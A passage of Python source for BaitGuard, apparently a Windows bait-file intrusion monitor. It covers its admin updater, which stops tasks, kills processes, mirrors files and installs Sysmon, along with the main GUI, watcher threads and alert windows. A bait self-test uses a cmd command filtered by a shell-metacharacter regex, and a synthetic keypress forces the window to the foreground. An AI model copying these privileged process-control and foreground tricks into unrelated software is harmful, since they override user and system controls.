           "BaitGuard wird gestartet", "Fertig – BaitGuard läuft", "Update fehlgeschlagen", "Schließen"),
    "es": ("Actualizando BaitGuard", "Deteniendo la protección", "Reemplazando archivos", "Actualizando la supervisión",
           "Iniciando BaitGuard", "Listo: BaitGuard está en marcha", "Error en la actualización", "Cerrar"),
    "fr": ("Mise à jour de BaitGuard", "Arrêt de la protection", "Remplacement des fichiers", "Mise à jour de la surveillance",
           "Démarrage de BaitGuard", "Terminé – BaitGuard est actif", "Échec de la mise à jour", "Fermer"),
    "it": ("Aggiornamento di BaitGuard", "Arresto della protezione", "Sostituzione dei file", "Aggiornamento del monitoraggio",
           "Avvio di BaitGuard", "Fatto – BaitGuard è attivo", "Aggiornamento non riuscito", "Chiudi"),
    "nl": ("BaitGuard wordt bijgewerkt", "Beveiliging wordt gestopt", "Bestanden worden vervangen", "Bewaking wordt bijgewerkt",
           "BaitGuard wordt gestart", "Klaar – BaitGuard draait", "Bijwerken mislukt", "Sluiten"),
    "pt": ("Atualizando o BaitGuard", "Parando a proteção", "Substituindo arquivos", "Atualizando o monitoramento",
           "Iniciando o BaitGuard", "Pronto – o BaitGuard está em execução", "Falha na atualização", "Fechar"),
    "pl": ("Aktualizacja BaitGuard", "Zatrzymywanie ochrony", "Zastępowanie plików", "Aktualizacja monitorowania",
           "Uruchamianie BaitGuard", "Gotowe – BaitGuard działa", "Aktualizacja nie powiodła się", "Zamknij"),
    "tr": ("BaitGuard güncelleniyor", "Koruma durduruluyor", "Dosyalar değiştiriliyor", "İzleme güncelleniyor",
           "BaitGuard başlatılıyor", "Tamam – BaitGuard çalışıyor", "Güncelleme başarısız", "Kapat"),
    "ru": ("Обновление BaitGuard", "Остановка защиты", "Замена файлов", "Обновление мониторинга",
           "Запуск BaitGuard", "Готово – BaitGuard работает", "Не удалось обновить", "Закрыть"),
}

# Knoepfe: Pausieren, Fortsetzen, Stoppen, Hinweis bei Pause, Meldung nach Stopp
UPDATER_BTN = {
    "en": ("Pause installation", "Resume installation", "Stop installation", "Paused - protection stays off until you resume or stop.",
           "Stopped - the old version is running again"),
    "de": ("Installation pausieren", "Installation fortsetzen", "Installation stoppen", "Pausiert – der Schutz bleibt aus, bis du fortsetzt oder stoppst.",
           "Gestoppt – die alte Version läuft wieder"),
    "es": ("Pausar instalación", "Reanudar instalación", "Detener instalación", "En pausa: la protección sigue apagada hasta que reanudes o detengas.",
           "Detenido: la versión anterior vuelve a funcionar"),
    "fr": ("Mettre en pause", "Reprendre l'installation", "Arrêter l'installation", "En pause : la protection reste coupée jusqu'à la reprise ou l'arrêt.",
           "Arrêté : l'ancienne version fonctionne à nouveau"),
    "it": ("Metti in pausa", "Riprendi installazione", "Interrompi installazione", "In pausa: la protezione resta spenta finché non riprendi o interrompi.",
           "Interrotto: la versione precedente è di nuovo attiva"),
    "nl": ("Installatie pauzeren", "Installatie hervatten", "Installatie stoppen", "Gepauzeerd – de beveiliging blijft uit tot je hervat of stopt.",
           "Gestopt – de oude versie draait weer"),
    "pt": ("Pausar instalação", "Retomar instalação", "Parar instalação", "Em pausa: a proteção fica desligada até você retomar ou parar.",
           "Parado: a versão antiga está em execução novamente"),
    "pl": ("Wstrzymaj instalację", "Wznów instalację", "Zatrzymaj instalację", "Wstrzymano – ochrona pozostaje wyłączona do wznowienia lub zatrzymania.",
           "Zatrzymano – stara wersja znów działa"),
    "tr": ("Kurulumu duraklat", "Kuruluma devam et", "Kurulumu durdur", "Duraklatıldı – devam edene veya durdurana kadar koruma kapalı kalır.",
           "Durduruldu – eski sürüm yeniden çalışıyor"),
    "ru": ("Приостановить установку", "Продолжить установку", "Остановить установку", "Пауза – защита выключена, пока вы не продолжите или не остановите.",
           "Остановлено – снова работает старая версия"),
}

UPDATER_HTML = r"""<!doctype html><html><head><meta charset="utf-8"><style>
:root{--bg:#070910;--text:#eef1fa;--muted:#9aa3b8;--green:#3ddc84;--red:#ff4d5e}
*{box-sizing:border-box}html,body{margin:0;height:100%}
body{background:var(--bg);color:var(--text);font-family:"Segoe UI Variable Text","Segoe UI",system-ui,sans-serif;overflow:hidden;user-select:none}
.aurora{position:fixed;inset:-20%;filter:blur(70px) saturate(140%);opacity:.75;pointer-events:none}
.aurora i{position:absolute;border-radius:50%}
.aurora i:nth-child(1){width:46vw;height:46vw;left:8%;top:6%;background:#2b5cff}
.aurora i:nth-child(2){width:38vw;height:38vw;right:6%;top:18%;background:#7a3cff}
.aurora i:nth-child(3){width:34vw;height:34vw;left:30%;bottom:0;background:#00c2a8}
.titlebar{position:relative;z-index:3;height:38px;display:flex;align-items:center;gap:8px;padding-left:14px;background:rgba(255,255,255,.04);border-bottom:1px solid rgba(255,255,255,.08)}
.titlebar span{font-size:12.5px;font-weight:600;color:var(--muted);flex:1}
.titlebar button{all:unset;display:none;width:46px;height:38px;place-items:center;font:10px "Segoe Fluent Icons","Segoe MDL2 Assets";color:var(--text)}
.titlebar button:hover{background:#e5384c}
.card{position:relative;z-index:2;margin:20px;padding:22px 24px;border-radius:22px;background:rgba(255,255,255,.07);border:1px solid rgba(255,255,255,.14);backdrop-filter:blur(24px) saturate(160%);box-shadow:0 10px 40px rgba(0,0,0,.35)}
h1{font-size:18px;margin:0 0 14px;font-weight:600}
.s{display:flex;align-items:center;gap:12px;padding:7px 0;color:var(--muted);font-size:14px}
.s.run,.s.ok{color:var(--text)}
.ic{width:20px;height:20px;border-radius:50%;border:2px solid rgba(255,255,255,.22);flex:none;display:grid;place-items:center;font-size:11px;font-weight:700;font-style:normal}
.run .ic{border-top-color:#5b8cff;animation:sp .8s linear infinite}
.pz .ic{animation:none;background:#ffb020;border-color:#ffb020}
.pz .ic::after{content:"";width:8px;height:9px;background:linear-gradient(90deg,#3a2600 0 3px,transparent 3px 5px,#3a2600 5px)}
.pz span{color:#ffb020}
.ok .ic{background:var(--green);border-color:var(--green);color:#06210f}.ok .ic::after{content:"\2713"}
.fail{color:var(--text)}.fail .ic{background:var(--red);border-color:var(--red);color:#fff}.fail .ic::after{content:"\2715"}
@keyframes sp{to{transform:rotate(360deg)}}
#msg{margin-top:12px;font-size:15px;font-weight:600;min-height:22px}#msg.ok{color:var(--green)}#msg.bad{color:var(--red)}#msg.warn{color:#ffb020;font-size:13.5px;font-weight:500}
#ctl{display:flex;gap:10px;margin-top:16px;flex-wrap:wrap}
#ctl button{all:unset;padding:8px 16px;border-radius:999px;background:rgba(255,255,255,.12);border:1px solid rgba(255,255,255,.2);font-size:13px;font-weight:600;cursor:pointer}
#ctl button:hover{background:rgba(255,255,255,.2)}#ctl button.stop:hover{background:rgba(255,77,94,.5);border-color:rgba(255,77,94,.7)}#ctl button:disabled{opacity:.4;cursor:default}
#cl{all:unset;display:none;margin-top:12px;padding:8px 18px;border-radius:999px;background:rgba(255,255,255,.12);border:1px solid rgba(255,255,255,.2);font-size:13px}
</style></head><body>
<div class="aurora"><i></i><i></i><i></i></div>
<div class="titlebar pywebview-drag-region"><svg width="16" height="16" viewBox="0 0 64 64"><path d="M32 4 58 14 54 40 32 60 10 40 6 14Z" fill="#3ddc84"/><path d="M20 32 29 41 45 23" fill="none" stroke="#070910" stroke-width="6"/></svg><span>BaitGuard</span><button id="tb-close" onmousedown="event.stopPropagation()" onclick="pywebview.api.close_win()">&#xE8BB;</button></div>
<div class="card"><h1 id="h"></h1><div id="steps"></div><div id="msg"></div><div id="ctl"><button id="bp"></button><button id="bs" class="stop"></button></div><button id="cl" onclick="pywebview.api.close_win()"></button></div>
<script>
function init(d){document.getElementById('h').textContent=d.title;var box=document.getElementById('steps');box.textContent='';
 d.labels.forEach(function(t,i){var r=document.createElement('div');r.className='s';r.id='s'+i;var ic=document.createElement('i');ic.className='ic';
  var sp=document.createElement('span');sp.textContent=t;r.append(ic,sp);box.append(r);});document.getElementById('cl').textContent=d.close;
 var bp=document.getElementById('bp'),bs=document.getElementById('bs');bp.textContent=d.btn[0];bs.textContent=d.btn[2];
 bp.onclick=function(){pywebview.api.pause_toggle().then(function(p){bp.textContent=p?d.btn[1]:d.btn[0];var m=document.getElementById('msg');m.textContent=p?d.btn[3]:'';m.className=p?'warn':'';PZ=p;document.querySelectorAll('.s.run').forEach(function(e){e.classList.toggle('pz',p);});});};
 bs.onclick=function(){bs.disabled=true;bp.disabled=true;pywebview.api.stop_install();};}
var PZ=false;
function step(i,st){document.getElementById('s'+i).className='s '+st+(PZ&&st=='run'?' pz':'');}
function fin(ok,txt){document.getElementById('ctl').style.display='none';var m=document.getElementById('msg');m.textContent=txt;m.className=ok?'ok':'bad';
 if(!ok){document.getElementById('tb-close').style.display='grid';document.getElementById('cl').style.display='inline-block';}}
</script></body></html>"""


def updater_mode(exe_dir):
    """Aus welchem Ordner laeuft der Updater? 'public' = admin-geschuetzter Update-Ordner, 'local' = eigener Build im
    Benutzerordner (nur Entwicklung), sonst None. Nur der eigene Ordner zaehlt: BaitGuard.exe --updater installiert
    nie ein fremdes Verzeichnis, auch wenn jemand es dem Aufruf mitgibt."""
    def norm(p):
        return os.path.normcase(os.path.abspath(p))
    d = norm(exe_dir)
    if d == norm(PROGRAM_DIR):
        return None
    if d == norm(os.path.join(APP_DIR, "update", "BaitGuard")):
        return "public"
    if d == norm(os.path.join(os.environ.get("USERPROFILE", ""), "BaitGuard", "dist_new", "BaitGuard")):
        return "local"
    return None


def run_updater():
    """Ersetzt Program Files durch den Ordner, aus dem diese .exe laeuft - mit eigenem Fenster statt CMD."""
    for k in [k for k in os.environ if k.upper().startswith("WEBVIEW2_")]:
        del os.environ[k]
    import psutil
    import webview
    src = os.path.dirname(os.path.abspath(sys.executable))
    mode = updater_mode(src)
    if not mode:
        msgbox("Update abgebrochen: BaitGuard.exe liegt nicht an einem erlaubten Ort.")
        return
    repo = os.path.join(os.environ.get("USERPROFILE", ""), "BaitGuard")
    load_settings()
    T = UPDATER_TEXT.get(cur_lang(), UPDATER_TEXT["en"])
    labels = [T[1], T[2]] + ([T[3]] if mode == "local" else []) + [T[4]]
    win = webview.create_window("BaitGuard", html=UPDATER_HTML, js_api=None, width=460, height=470, resizable=False,
                                frameless=True, easy_drag=False, on_top=True, background_color="#070910", hidden=True)

    def close_win():
        win.destroy()

    go, stopped = threading.Event(), threading.Event()
    go.set()

    cur_proc = [None]

    def freeze_child(on):
        """Laufenden Kindprozess (robocopy, schtasks ...) sofort anhalten bzw. weiterlaufen lassen."""
        p = cur_proc[0]
        if p is None or p.poll() is not None:
            return
        try:
            pr = psutil.Process(p.pid)
            for q in [pr] + pr.children(recursive=True):
                q.suspend() if on else q.resume()
        except psutil.Error:
            pass

    def pause_toggle():
        if go.is_set():
            go.clear()
            freeze_child(True)
        else:
            freeze_child(False)
            go.set()
        return not go.is_set()

    def stop_install():
        stopped.set()
        if not go.is_set():
            freeze_child(False)
        go.set()

    win.expose(close_win, pause_toggle, stop_install)
    B = UPDATER_BTN.get(cur_lang(), UPDATER_BTN["en"])
    ulog = os.path.join(repo, "update.log") if mode == "local" else None

    def note(t):
        log(t)
        if ulog:
            try:
                with open(ulog, "a", encoding="utf-8") as f:
                    f.write(f"{datetime.datetime.now():%H:%M:%S} {t}\n")
            except OSError:
                pass

    def sh(args, timeout=120):
        go.wait()  # pausiert: nichts Neues starten
        p = subprocess.Popen(args, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
                             creationflags=subprocess.CREATE_NO_WINDOW)
        cur_proc[0] = p
        if not go.is_set():
            freeze_child(True)  # Pause kam genau zwischen Warten und Start
        active = 0.0
        while True:
            try:
                p.communicate(timeout=0.2)
                break
            except subprocess.TimeoutExpired:
                if go.is_set():
                    active += 0.2  # Pausenzeit zaehlt nicht zum Zeitlimit
                if active >= timeout:
                    p.kill()
                    raise
        note(f"Update: {os.path.basename(args[0])} -> {p.returncode}")
        return p.returncode

    def ui(code):
        if win.events.loaded.is_set():  # evaluate_js wartet sonst ewig auf die Seite: das Update darf nie haengen
            try:
                win.evaluate_js(code)
            except Exception as e:
                log(f"Update-Fenster: {e!r}")

    def to_front():
        """Fenster kurz ganz nach vorn (auch ueber Spiele), damit man das Update bemerkt; danach normal, ein Klick aufs Spiel legt es dahinter."""
        try:
            u = ctypes.WinDLL("user32")
            u.SetWindowPos.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_uint]
            h = win.native.Handle.ToInt64()
            u.keybd_event(0x12, 0, 0, 0); u.keybd_event(0x12, 0, 2, 0)  # Alt-Tipp: Windows erlaubt dann den Vordergrund-Wechsel
            u.SetForegroundWindow(ctypes.c_void_p(h))
            u.SetWindowPos(h, ctypes.c_void_p(-1), 0, 0, 0, 0, 0x53)  # HWND_TOPMOST, NOMOVE|NOSIZE|SHOWWINDOW|NOACTIVATE
            threading.Timer(3.0, lambda: u.SetWindowPos(h, ctypes.c_void_p(-2), 0, 0, 0, 0, 0x13)).start()  # HWND_NOTOPMOST
        except Exception as e:
            log(f"Update-Fenster nicht nach vorn: {e!r}")

    cur = [0]

    def step(i, fn):
        cur[0] = i
        ui(f"step({i},'run')")
        fn()
        ui(f"step({i},'ok')")

    def stop():
        try:
            open(CLEAN_EXIT, "w").close()  # sauber beendet: beim naechsten Start kein Abschuss-Alarm
            mark_updater()  # Datenordner nur fuer Admins schreibbar: der Waechter kennt so den Updater
        except OSError:
            pass
        sh([sysexe("schtasks.exe"), "/change", "/tn", "BaitGuard", "/disable"])  # Waechter-Aufgabe darf die alte Version nicht neu starten
        sh([sysexe("schtasks.exe"), "/end", "/tn", "BaitGuard"])
        me = os.getpid()
        for p in psutil.process_iter(["name", "pid"]):
            if (p.info["name"] or "").lower() == "baitguard.exe" and p.info["pid"] != me:
                try:
                    p.kill()
                except psutil.Error:
                    pass
        time.sleep(2)

    def copy():
        if sh([sysexe("robocopy.exe"), src, PROGRAM_DIR, "/MIR", "/R:3", "/W:1", "/NFL", "/NDL", "/NJH", "/NJS"], 600) >= 8:
            raise RuntimeError("robocopy")  # 0-7 = Erfolg (auch: nichts zu kopieren), ab 8 = Fehler

    def monitoring():  # nur lokal: Sysmon-Konfiguration und eigene Haertung aus dem Entwicklungsordner
        sm, cfg = os.path.join(repo, "sysmon", "Sysmon64.exe"), os.path.join(repo, "sysmon-config.xml")
        if os.path.isfile(sm) and os.path.isfile(cfg):
            have = sh([sysexe("sc.exe"), "query", "Sysmon64"]) == 0
            sh([sm, "-c", cfg] if have else [sm, "-accepteula", "-i", cfg], 300)
        hard = os.path.join(repo, "lokal-haertung.cmd")
        if os.path.isfile(hard):
            sh([sysexe("cmd.exe"), "/d", "/c", hard], 300)

    def start():
        sh([sysexe("schtasks.exe"), "/change", "/tn", "BaitGuard", "/enable"])
        if sh([sysexe("schtasks.exe"), "/run", "/tn", "BaitGuard"]) != 0:  # Aufgabe fehlt (z. B. nach Deinstallation): direkt starten
            subprocess.Popen([os.path.join(PROGRAM_DIR, "BaitGuard.exe")], cwd=PROGRAM_DIR, close_fds=True,
                             creationflags=subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP)
        time.sleep(1.5)

    def work():
        show_cloaked(win, 8)  # erst hier: die Oberflaeche laeuft, das Fenster existiert
        if not win.events.loaded.wait(30):
            bring_in(win)
            log("Update-Fenster laedt nicht - Update laeuft trotzdem weiter")
        ui("init(%s)" % json.dumps({"title": T[0], "labels": labels, "close": T[7], "btn": B}))
        time.sleep(0.15)  # ein paar Bilder zeichnen lassen, dann erst zeigen
        bring_in(win)
        to_front()
        note(f"Update gestartet ({mode}) aus {src}")
        try:
            steps = [stop, copy] + ([monitoring] if mode == "local" else []) + [start]
            copied = False
            for i, fn in enumerate(steps):
                ui(f"step({i},'run')")  # schon vor dem Warten sichtbar: bei Pause zeigt genau dieser Schritt das Pause-Zeichen
                go.wait()  # Pause: zwischen den Schritten warten
                if stopped.is_set() and not copied:
                    note("Update vom Nutzer gestoppt - alte Version wird wieder gestartet")
                    ui(f"step({i},'')")
                    if i > 0:
                        start()  # Schutz war schon aus: Waechter-Aufgabe wieder an, alte Dateien sind unveraendert
                    ui("fin(true,%s)" % json.dumps(B[4]))
                    time.sleep(2.5)
                    win.destroy()
                    return
                if stopped.is_set() and fn is not start and fn is not copy:
                    continue  # nach dem Kopieren nur noch starten (halb installiert waere schlechter)
                step(i, fn)
                copied = copied or fn is copy
            ui("fin(true,%s)" % json.dumps(T[5]))
            time.sleep(2.5)
            win.destroy()
        except Exception as e:
            note(f"Update fehlgeschlagen: {e!r}")
            ui(f"step({cur[0]},'fail')")
            ui("fin(false,%s)" % json.dumps(f"{T[6]}: {str(e)[:60]}"))

    webview.start(work, private_mode=True)


SHOW_EVENT = "Global\\BaitGuard-Show"


def signal_show():
    """Laufende (Admin-)Instanz bitten, ihr Fenster zu zeigen. Sie startet evtl. gerade erst: bis 30 s warten."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.OpenEventW.restype = ctypes.c_void_p
    k32.SetEvent.argtypes = k32.CloseHandle.argtypes = [ctypes.c_void_p]
    # wir duerfen nach vorne (vom Nutzer/Setup gestartet): dieses Recht an die laufende Instanz weitergeben
    ctypes.windll.user32.AllowSetForegroundWindow(ctypes.c_uint32(0xFFFFFFFF))  # ASFW_ANY
    for _ in range(60):
        h = k32.OpenEventW(0x0002, False, SHOW_EVENT)  # EVENT_MODIFY_STATE
        if h:
            k32.SetEvent(h)
            k32.CloseHandle(h)
            return True
        time.sleep(0.5)
    return False


def run_gui():
    # WEBVIEW2_*-Variablen stehen in HKCU (jeder Nutzer schreibbar) und koennten den Browser des
    # ADMIN-Prozesses auf eine fremde exe/Debug-Schnittstelle umlenken. Vor dem Laden entfernen.
    for _k in [k for k in os.environ if k.upper().startswith("WEBVIEW2_")]:
        del os.environ[_k]

    # nur eine Instanz (Autostart + Doppelklick auf die .bat wuerden sonst doppelt laufen)
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateMutexW.restype = ctypes.c_void_p
    k32.OpenEventW.restype = k32.CreateEventW.restype = ctypes.c_void_p
    k32.SetEvent.argtypes = k32.CloseHandle.argtypes = [ctypes.c_void_p]
    k32.WaitForSingleObject.argtypes = [ctypes.c_void_p, ctypes.c_uint32]
    k32.CreateMutexW(None, False, "Global\\BaitGuard")
    if ctypes.get_last_error() == 183 and other_instance_running():  # ERROR_ALREADY_EXISTS
        if "--show" in sys.argv:  # Startmenue/Setup: laufendes BaitGuard soll sein Fenster zeigen
            signal_show()
        return
    # sofort anlegen, nicht erst nach dem Auslegen der Koeder: sonst geht ein --show-Zuruf verloren
    show_ev = k32.CreateEventW(None, False, False, SHOW_EVENT)
    # erst nach dem Instanz-Check laden: ein --show-Zuruf soll nicht auf pythonnet/WebView warten
    import webview
    import psutil
    events = queue.Queue()
    watcher = Watcher(events)
    try:
        secure_data_dir()
        load_settings()
        install_program()
        set_audit(True)  # einmal beim Start vollstaendig setzen (auch "Handleaenderung")
        state, problems = install_baits()
    except Exception as e:
        msgbox(f"Koeder konnten nicht ausgelegt werden:\n{e}")
        return
    watcher.update(state)
    for problem in problems:
        watcher.report(*problem)
    def autostart():
        try:
            set_autostart(True)
        except Exception as e:
            log(f"Autostart einrichten fehlgeschlagen: {e}")
    # PowerShell + ScheduledTasks-Modul brauchen 1-2 s: nicht vor dem Dashboard abwarten
    threading.Thread(target=autostart, daemon=True).start()
    watcher.start()
    try:
        with open(LAST_SEEN) as f:
            since = datetime.datetime.strptime(f.read().strip(), "%Y-%m-%dT%H:%M:%S.%fZ")
        since = since.replace(tzinfo=datetime.timezone.utc)
        # Letztes Lebenszeichen nach dem PC-Start, aber kein sauberes Beenden -> jemand hat BaitGuard abgeschossen
        if not os.path.exists(CLEAN_EXIT) and since.timestamp() > psutil.boot_time():
            watcher.report("BaitGuard", f"wurde um ca. {since.astimezone():%H:%M} Uhr unerwartet beendet "
                                        "(abgemeldet? sonst hat es jemand abgeschossen)")
        watcher.planned_stop = os.path.exists(CLEAN_EXIT)
        watcher.replay_since(since)
    except (OSError, ValueError):
        pass  # erster Start: nichts nachzumelden
    except Exception as e:
        log(f"Nachmelden fehlgeschlagen: {e!r}")
    if os.path.exists(CLEAN_EXIT):
        os.remove(CLEAN_EXIT)
    beat()  # sofort ticken: die Minuten-Aufgabe soll diese frische Instanz nicht fuer haengend halten
    threading.Thread(target=heartbeat_loop, daemon=True).start()
    threading.Thread(target=guard_loop, args=(watcher,), daemon=True).start()
    threading.Thread(target=frozen_watch, args=(watcher,), daemon=True).start()
    threading.Thread(target=autostart_loop, args=(watcher,), daemon=True).start()
    threading.Thread(target=_safe_thread, args=(autostart_notify,), daemon=True).start()
    threading.Thread(target=clipboard_guard, args=(watcher,), daemon=True).start()
    t_guard = time.time()

    def tr(t):
        return translate(t, cur_lang())

    def tr_row(r):
        """Zeilen bleiben intern deutsch, Uebersetzung erst bei der Ausgabe: Sprachwechsel wirkt sofort auf alles."""
        if cur_lang() == "de":
            return r
        return dict(r, what=tr(r["what"]), action=tr(r["action"]),
                    object=r["object"] if r["pid"] else tr(r["object"]), obj=r["obj"] if r["pid"] else tr(r["obj"]))
    page = open(UI_FILE, encoding="utf-8").read()
    sysmon_on, defender_on = bool(watcher.sysmon_sub), bool(watcher.defender_sub)
    rows, alerts, alert_wins = [], {}, {}  # Zeilen fuer die Liste; offene Meldungs-Fenster
    flags = {"alarm": False, "unseen": False, "seq": 0}
    lock = threading.Lock()

    def set_alarm(on):
        flags["alarm"] = on
        if not on:
            flags["unseen"] = False
        tray.icon = shield_icon(on)
        tray.title = TRAY_TEXT[cur_lang()][4 if on else 3]

    def close_alert(aid):
        """Meldung erledigt. Letzte offene Meldung + nichts mehr eingefroren -> Schild wieder gruen."""
        w = alert_wins.pop(aid, None)
        alerts.pop(aid, None)
        if w:
            try:
                w.destroy()
            except Exception:
                pass  # schon zu
        if not FROZEN and not flags["unseen"] and not alert_wins:
            set_alarm(False)

    def alert(row):
        # hoechstens 3 Fenster gleichzeitig, der Rest steht in der Liste (sonst Fenster-Flut)
        if len(alert_wins) >= 3:
            flags["unseen"] = True  # Alarm ohne Fenster: Schild bleibt rot, bis von Hand zurueckgesetzt
            return
        aid = row["id"]
        alerts[aid] = row
        w = webview.create_window("BaitGuard - " + TRAY_TEXT[cur_lang()][5],
                                  html=page.replace("<script>", f"<script>window.BG_ALERT={aid};", 1),
                                  js_api=None, width=520, height=400, on_top=True, resizable=False,
                                  frameless=True, easy_drag=False, background_color="#070910", hidden=True)
        expose_api(w)
        alert_wins[aid] = w
        show_cloaked(w, 4)
        w.events.closed += lambda: close_alert(aid) if aid in alert_wins else None

    def fit_alert(aid, content_h):
        """Fensterhoehe = Inhalt + Titelleiste/Rahmen (Fenstergroesse umfasst beides), ohne Scrollleiste."""
        w = alert_wins.get(aid)
        if not w or not w.native:
            return
        f = w.native
        chrome = (f.Height - f.ClientSize.Height) / (getattr(f, "_scale", 1) or 1)
        w.resize(520, int(min(max(content_h + chrome, 240), 760)))
        time.sleep(0.15)  # nach der Groessenaenderung neu malen lassen, sonst ~0,1 s schwarz
        bring_in(w)  # Inhalt steht und passt: jetzt erst zeigen

    def pick_folder():
        r = main.create_file_dialog(webview.FileDialog.FOLDER, directory=os.environ.get("USERPROFILE", ""))
        return r[0] if r else ""

    def bait_change(change):
        """Aenderung und sofortiges Neu-Auslegen ohne Ueberschneidung mit der 15-s-Selbstpruefung."""
        with GUARD_LOCK:
            try:
                err = change()
                if not err:
                    state, problems = install_baits()
                    watcher.update(state)
                    for problem in problems:
                        watcher.report(*problem)
            except Exception as e:  # auch pywintypes.error (kein OSError)
                log(f"Koeder-Aenderung fehlgeschlagen: {e!r}")
                return "error"
        return err

    def notify(row):
        """Windows-Benachrichtigung unten rechts, verschwindet von selbst."""
        row = tr_row(row)
        text = (f"{row['prog']}: {row['what']}" if row["pid"] else f"{row['object']} {row['what']}")
        if row["allowable"]:
            text += " - " + TRAY_TEXT[cur_lang()][6]
        try:
            tray.notify(text[:250], "BaitGuard")
        except Exception as e:
            log(f"Benachrichtigung fehlgeschlagen: {e!r}")

    def run_test():
        # cmd.exe liest den Koeder selbst ("type") und wartet dann 60 s -> wird eingefroren
        baits = [x["path"] for x in load_state()]
        if not baits:
            return
        p0 = baits[0]
        if re.search(r'[&|<>^"%\r\n]', p0):  # Pfad mit Shell-Sonderzeichen nie an cmd geben
            log(f"Test abgebrochen - verdaechtiger Koederpfad: {p0!r}")
            return
        # Liste statt Shell-Zeichenkette: der Pfad ist ein eigenes Argument und wird nicht als Befehl gedeutet
        subprocess.Popen([sysexe("cmd.exe"), "/d", "/c", "type", p0, "&", "ping", "-n", "60", "127.0.0.1"],
                         creationflags=subprocess.CREATE_NO_WINDOW)

    def scan_pc():
        def run():
            found = defender_scan()
            watcher.report("Defender-Schnellscan", {True: "hat Schadsoftware gefunden und entfernt - Details in "
                                                          "Windows-Sicherheit > Schutzverlauf",
                                                    False: "fertig - nichts gefunden",
                                                    None: "nicht moeglich (Defender fehlt oder ist aus)"}[found],
                           alarm=found is not False)
        watcher.report("Defender-Schnellscan", "laeuft (dauert einige Minuten) ...", alarm=False)
        threading.Thread(target=run, daemon=True).start()

    def check_update():
        try:
            tag, zip_url, sha_url = latest_release()
        except Exception as e:  # offline, GitHub-Limit: still weiter, naechster Versuch morgen
            log(f"Info: Update-Pruefung fehlgeschlagen: {e!r}")
            return None
        newer = version_tuple(tag) > version_tuple(VERSION) and zip_url and sha_url
        flags["update"] = {"tag": tag, "zip": zip_url, "sha": sha_url} if newer else None
        return flags["update"]

    def wait_for_updater(folder, timeout=120):
        """Startet der Updater wirklich? Wird die Windows-Abfrage abgelehnt, kommt keiner: dann nicht ewig
        "Update laeuft" zeigen. Erkennung: Abfrage-Fenster (consent.exe) ist zu und kein Updater laeuft."""
        folder = os.path.normcase(os.path.abspath(folder)) + "\\"
        end, seen, gone = time.time() + timeout, False, None
        while time.time() < end:
            names = []
            for p in psutil.process_iter(["name", "exe"]):
                n = (p.info["name"] or "").lower()
                names.append(n)
                if n == "baitguard.exe" and os.path.normcase(p.info["exe"] or "").startswith(folder):
                    hide_main()  # nur das Update-Fenster soll sichtbar sein
                    return True
            if "consent.exe" in names:
                seen, gone = True, None
            elif seen:
                gone = gone or time.time()
                if time.time() - gone > 3:
                    break
            time.sleep(0.3)
        log("Update abgebrochen: Windows-Abfrage abgelehnt oder Updater nicht gestartet")
        return False

    def run_update():
        if GITHUB_REPO and getattr(sys, "frozen", False):
            upd = check_update()
            if not upd:
                return TRAY_TEXT[cur_lang()][7]
            log(f"Update auf {upd['tag']} gestartet")
            try:
                hide_main()  # nur das Update-Fenster soll sichtbar sein
                install_update(upd["zip"], upd["sha"])
            except Exception as e:
                log(f"Update fehlgeschlagen: {e!r}")
                return str(e)
            return ""
        repo = os.path.join(os.environ.get("USERPROFILE", ""), "BaitGuard")
        # Ein lokaler Build liegt im Benutzerordner: jedes Programm des Benutzers koennte die .exe dort austauschen.
        # Nie direkt aus BaitGuard (Admin) starten, sonst bekaeme fremder Code Admin-Rechte ohne UAC-Abfrage.
        # Updates von GitHub (oben) laufen ohne Abfrage: sie liegen im Admin-Ordner und sind per Pruefsumme geprueft.
        cmd = next((p for p in (os.path.join(repo, "BaitGuard-Update.lnk"), os.path.join(repo, "update-und-sysmon.cmd"))
                    if os.path.exists(p)), os.path.join(repo, "BaitGuard-Update.lnk"))  # Verknuepfung: eigenes Fenster
        if not os.path.exists(cmd):
            return f"Update-Datei nicht gefunden:\n{cmd}"
        log("Update gestartet (lokales Skript, Windows fragt nach Admin-Rechten)")
        # Das Skript liegt im Benutzerordner: jedes Programm des Benutzers koennte es veraendern. Deshalb nie
        # direkt aus BaitGuard (Admin) starten, sondern ueber den Explorer als normaler Benutzer -> UAC-Abfrage.
        subprocess.Popen([os.path.join(os.environ.get("SystemRoot", "C:\Windows"), "explorer.exe"), cmd])
        if not cmd.endswith(".lnk"):
            return ""
        return "" if wait_for_updater(os.path.join(repo, "dist_new")) else "denied"

    def quit_app():
        STOPPING.set()
        try:
            open(CLEAN_EXIT, "w").close()  # sauber beendet: beim naechsten Start kein Abschuss-Alarm
        except OSError:
            pass
        tray.stop()
        for w in list(alert_wins.values()) + [main]:
            try:
                w.destroy()
            except Exception:
                pass

    class Api:
        """Alles, was das Fenster (JavaScript) aufrufen darf. Werte aus dem Fenster gelten als unsicher."""

        def state(self, since=0):
            since = since if isinstance(since, int) else 0
            with lock:
                new = [r for r in rows if r["id"] > since]
            upd = flags.get("update")
            return {"lang": cur_lang(), "baits": [x["path"] for x in load_state()], "sysmon": sysmon_on and watcher.sysmon_alive, "defender": defender_on, "version": VERSION,
                    "update": upd["tag"] if upd else "",
                    "alarm": flags["alarm"], "settings": dict(SETTINGS), "rows": [tr_row(r) for r in new],
                    "frozen": list(FROZEN)}

        def alert(self, aid):
            return tr_row(alerts[aid]) if aid in alerts else None

        def fit_alert(self, aid, h):
            if isinstance(aid, int) and isinstance(h, (int, float)) and not isinstance(h, bool):
                fit_alert(aid, int(h))

        def window_ctl(self, what):
            """Knoepfe der eigenen Titelleiste (Hauptfenster). Antwort: 'max' oder 'norm'."""
            if what == "min":
                main.minimize()
            elif what == "max":
                main.restore() if is_zoomed() else main.maximize()
            elif what == "close":
                hide_main()
            return "max" if is_zoomed() else "norm"

        def set_language(self, value):
            if value not in LANGS:
                return cur_lang()
            SETTINGS["language"] = value
            try:
                save_json(SETTINGS_FILE, SETTINGS)
            except OSError as e:
                log(f"Sprache nicht gespeichert: {e!r}")
            tray.update_menu()
            set_alarm(flags["alarm"])  # Tooltip in der neuen Sprache
            log(f"Sprache: {value}")
            return cur_lang()

        def close_alert(self, aid):
